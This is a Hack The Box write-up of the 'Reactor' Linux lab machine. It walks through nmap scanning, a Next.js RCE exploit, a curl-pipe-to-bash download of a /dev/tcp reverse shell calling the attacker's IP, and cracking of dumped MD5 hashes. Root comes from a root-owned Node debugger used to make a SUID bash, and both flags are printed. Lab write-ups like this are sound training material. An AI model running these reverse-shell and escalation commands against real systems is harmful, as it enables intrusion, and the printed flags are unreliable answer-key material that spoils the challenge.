# Reactor — Hack The Box Writeup

- **Machine:** Reactor
- **OS:** Linux (Ubuntu)
- **Difficulty:** Easy
- **Theme:** ReactorWatch Core Monitoring System — Nuclear Dynamics Corp.

> **Note on IPs:** HTB re-assigns the target IP on every spawn, so the target
> appears as `10.129.31.18`, `10.129.31.160`, `10.129.12.203`, and
> `10.129.245.214` at different points below. The attacker (tun0) IP also
> changed between sessions (`10.10.15.113` → `10.10.17.113`). Always substitute
> the **current** target IP and your **current** `tun0` IP.
>
> Check your attacker IP any time with:
> ```bash
> ip addr show tun0
> ```

---

## 0. Summary — Kill Chain

| Stage | Vector | Result |
|-------|--------|--------|
| Recon | `nmap` | SSH (22) + Next.js app (3000) |
| Foothold | CVE-2025-55182 (Next.js RCE) | Reverse shell as `node` |
| Loot | SQLite DB dump | MD5 hashes for `admin` + `engineer` |
| User | Crack hash → SSH password reuse | Shell as `engineer` + `user.txt` |
| Root | Root-owned Node `--inspect` debugger on `127.0.0.1:9229` | SUID bash → root + `root.txt` |

**Flags**
- `user.txt` → `6ed52a9807e3cee2e86da7b6aaab0f1d`
- `root.txt` → `8020630cb88b8e172e409c5d2f3dd761`

---

## 1. Enumeration

### 1.1 Initial port scan

First scan (quick, default scripts, no version detection):

```bash
nmap -sC -sT -T4 10.129.31.18 -Pn
```

Result:

```
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp
```

> **Trap:** Without `-sV`, nmap only *guesses* the service from the port number
> in `nmap-services`. Port 3000's default label is `ppp`, but that is almost
> never what is really running — 3000 is a very common **web app** port
> (Node.js, Grafana, Gitea, etc.). Do **not** conclude "no web server."

### 1.2 Service/version detection

Re-ran with version detection to identify what port 3000 really is:

```bash
nmap --min-rate 5000 -sC -sV 10.129.31.160
```

Key findings:

```
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
3000/tcp open  ppp?    (HTTP)
          X-Powered-By: Next.js
          Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, ...
          x-nextjs-cache / x-nextjs-prerender / x-nextjs-stale-time
```

So port 3000 is an **HTTP** service powered by **Next.js** (App Router / React
Server Components — headers indicate Next.js 13+).

### 1.3 Confirming the service manually

```bash
curl -i http://10.129.31.18:3000
```

### 1.4 Identifying the exact Next.js version

The `ps aux` output later confirmed it outright:

```
node ... next-server (v15.0.3)
```

Other techniques to fingerprint the version remotely (useful when `ps` isn't
available yet):

```bash
# Pull framework chunks and grep for version-like strings
curl -s http://TARGET:3000/_next/static/chunks/webpack-*.js -o webpack.js
grep -aoE "[0-9]+\.[0-9]+\.[0-9]+" webpack.js | sort -u

# Try source maps (if not stripped — leak full node_modules/next paths)
curl -s http://TARGET:3000/_next/static/chunks/<chunk>.js.map | grep -i version
```

**Version: Next.js 15.0.3** → vulnerable to **CVE-2025-55182**.

---

## 2. Foothold — CVE-2025-55182 (Next.js RCE)

### 2.1 Payload setup

The exploit achieves remote code execution and is told to run a command on the
target. We used the classic **download-and-execute** pattern: the target pulls a
script from our machine and pipes it to bash.

**`s.sh`** (reverse shell — the ONLY thing that belongs in this file):

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.17.113/9001 0>&1
```

Create it safely from the terminal (avoids nano paste mistakes):

```bash
printf '#!/bin/bash\nbash -i >& /dev/tcp/10.10.17.113/9001 0>&1\n' > s.sh
cat s.sh   # verify it contains exactly two lines
```

### 2.2 Three terminals (all must stay alive)

**Terminal 1 — listener** (catches the reverse shell):

```bash
nc -lvnp 9001
```

**Terminal 2 — HTTP server** (serves `s.sh`; run from the folder containing it):

```bash
cd ~/Downloads
sudo python3 -m http.server 80
```

> Sanity check before firing — confirm the file is actually served:
> ```bash
> curl http://10.10.17.113/s.sh
> ```

**Terminal 3 — fire the exploit:**

```bash
sudo python3 cve-2025-55182.py -t http://10.129.245.214:3000/ -c "curl http://10.10.17.113/s.sh|bash"
```

### 2.3 Command breakdown

| Part | Meaning |
|------|---------|
| `sudo python3 cve-2025-55182.py` | Run the PoC exploit locally |
| `-t http://10.129.245.214:3000/` | **Target** — the Next.js app (victim) |
| `-c "curl http://10.10.17.113/s.sh\|bash"` | Command run **on the target** after RCE |
| ↳ `curl http://10.10.17.113/s.sh` | Target downloads `s.sh` from **our** box |
| ↳ `\| bash` | Pipe the script straight into bash and run it |

> Two IPs, two roles:
> `10.129.245.214:3000` = victim (exploit lands here).
> `10.10.17.113` = us (target pulls payload from here + shell connects back here).
> Two separate services on our box: **port 80** (http.server, delivers the file)
> and **port 9001** (nc, catches the shell).

### 2.4 Shell caught

```
listening on [any] 9001 ...
connect to [10.10.17.113] from (UNKNOWN) [10.129.245.214] 43302
bash: cannot set terminal process group (1390): Inappropriate ioctl for device
bash: no job control in this shell
node@reactor:/opt/reactor-app$
```

Foothold obtained as the **`node`** service account.

### 2.5 Stabilize the shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z to background
stty raw -echo; fg
# press Enter twice
export TERM=xterm
```

---

## 3. Loot — Database Credentials

In the app directory (`/opt/reactor-app`) there was a SQLite database.

```bash
which sqlite3          # /usr/bin/sqlite3
sqlite3 reactor.db .dump
```

Relevant output:

```sql
CREATE TABLE users (id, username, password_hash, role, email);
INSERT INTO users VALUES(1,'admin','a203b22191d744a4e70ada5c101b17b8','administrator','admin@reactor.htb');
INSERT INTO users VALUES(2,'engineer','39d97110eafe2a9a68639812cd271e8e','operator','engineer@reactor.htb');
```

Two **32-hex, unsalted** hashes → **raw MD5**.

```bash
echo '39d97110eafe2a9a68639812cd271e8e' > hashes.txt
hashid 39d97110eafe2a9a68639812cd271e8e
```

### 3.1 Crack the engineer hash

```bash
# hashcat (mode 0 = raw MD5)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt

# or John
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# or quick online lookup: https://crackstation.net
```

The cracked `engineer` password is **reused** for the system account.

---

## 4. User

Password reuse → log in over SSH as `engineer`:

```bash
ssh engineer@reactor.htb
```

```
engineer@reactor:~$ cat user.txt
6ed52a9807e3cee2e86da7b6aaab0f1d
```

✅ **user.txt = `6ed52a9807e3cee2e86da7b6aaab0f1d`**

---

## 5. Privilege Escalation Enumeration

```bash
sudo -l
# Sorry, user engineer may not run sudo on reactor.   → dead end

getcap -r / 2>/dev/null
# (empty)                                             → dead end

find / -perm -4000 -type f 2>/dev/null
# chfn, umount, gpasswd, passwd, chsh, sudo,
# fusermount3, newgrp, mount, su, dbus/polkit helpers → all STANDARD, dead end

cat /etc/crontab
# only stock run-parts hourly/daily/weekly/monthly    → dead end

uname -a
# Linux reactor 6.8.0-117-generic ... x86_64

ss -tlnp
# LISTEN 127.0.0.1:9229   <-- interesting, localhost only
# LISTEN 0.0.0.0:22
# LISTEN *:3000

ps aux | grep -i node
# root ... /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

**The finding:** a **root-owned** Node.js process running with
`--inspect=127.0.0.1:9229`. That flag exposes the **Node debug inspector**,
which lets anyone who can reach the port execute arbitrary JavaScript *inside
that process* — i.e. **as root**. It's bound to localhost, but we're already on
the box, so localhost is reachable.

> **Takeaway:** always run `ss -tlnp` after a foothold and cross-reference
> localhost-only ports with `ps aux` to see **who** owns them. Internal services
> are often unauthenticated because the dev assumed "localhost = trusted."

---

## 6. Root — Node Inspector → SUID bash

Attach the Node debugger to the root process:

```bash
node inspect 127.0.0.1:9229
```

Confirm we are executing as root, then create a SUID copy of bash:

```javascript
debug> exec("process.getuid()")
0                                   // 0 = root — code here runs as root

debug> exec("process.mainModule.require('child_process').execSync('cp /bin/bash /tmp/r00t && chmod +s /tmp/r00t')")
Uint8Array(0)                       // empty buffer = success (cp/chmod print nothing)

debug> .exit
```

**What this does:**
- `process.getuid()` → `0` proves the debugged process is root.
- `child_process.execSync(...)` runs a shell command **as root**:
  - `cp /bin/bash /tmp/r00t` → root-owned copy of bash.
  - `chmod +s /tmp/r00t` → set the **SUID bit** (binary runs as its owner, root).

Run the SUID bash, preserving privileges:

```bash
/tmp/r00t -p
```

```
r00t-5.2# id
uid=1000(engineer) gid=1000(engineer) euid=0(root) egid=0(root) groups=0(root),...
r00t-5.2# cat /root/root.txt
8020630cb88b8e172e409c5d2f3dd761
```

> `-p` keeps the elevated `euid` (bash otherwise drops privileges when
> `euid != uid`). **`euid=0` = root.**

✅ **root.txt = `8020630cb88b8e172e409c5d2f3dd761`**

---

## 7. Lessons / Reusable Patterns

1. **`nmap` SERVICE column is a guess without `-sV`.** Port 3000 "ppp" was
   actually a Next.js web app. Always verify suspicious ports.
2. **Fingerprint the framework version**, then map it to a CVE. The whole
   "Reactor / Next.js" theme pointed at a known Next.js vuln.
3. **`curl … | bash` needs a server on the other end.** Port 80 = delivery
   (http.server), port 9001 = callback (nc). Two independent services.
4. **Reverse shell one-liner:** `bash -i >& /dev/tcp/<IP>/<PORT> 0>&1` — needs
   only bash; swap IP + port per engagement.
5. **Stabilize shells** with `python3 -c 'import pty; pty.spawn("/bin/bash")'`
   + `stty raw -echo; fg` + `export TERM=xterm`.
6. **Hunt stored creds** after a foothold (DBs, `.env`, configs). **Credential
   reuse** across app → system accounts is extremely common.
7. **Enumerate localhost services** (`ss -tlnp` + `ps aux`). A root-owned
   Node `--inspect` debugger = instant root code execution.
8. **SUID-bash trick:** any root-level code execution →
   `cp /bin/bash /tmp/r00t && chmod +s /tmp/r00t` → `/tmp/r00t -p` → root.
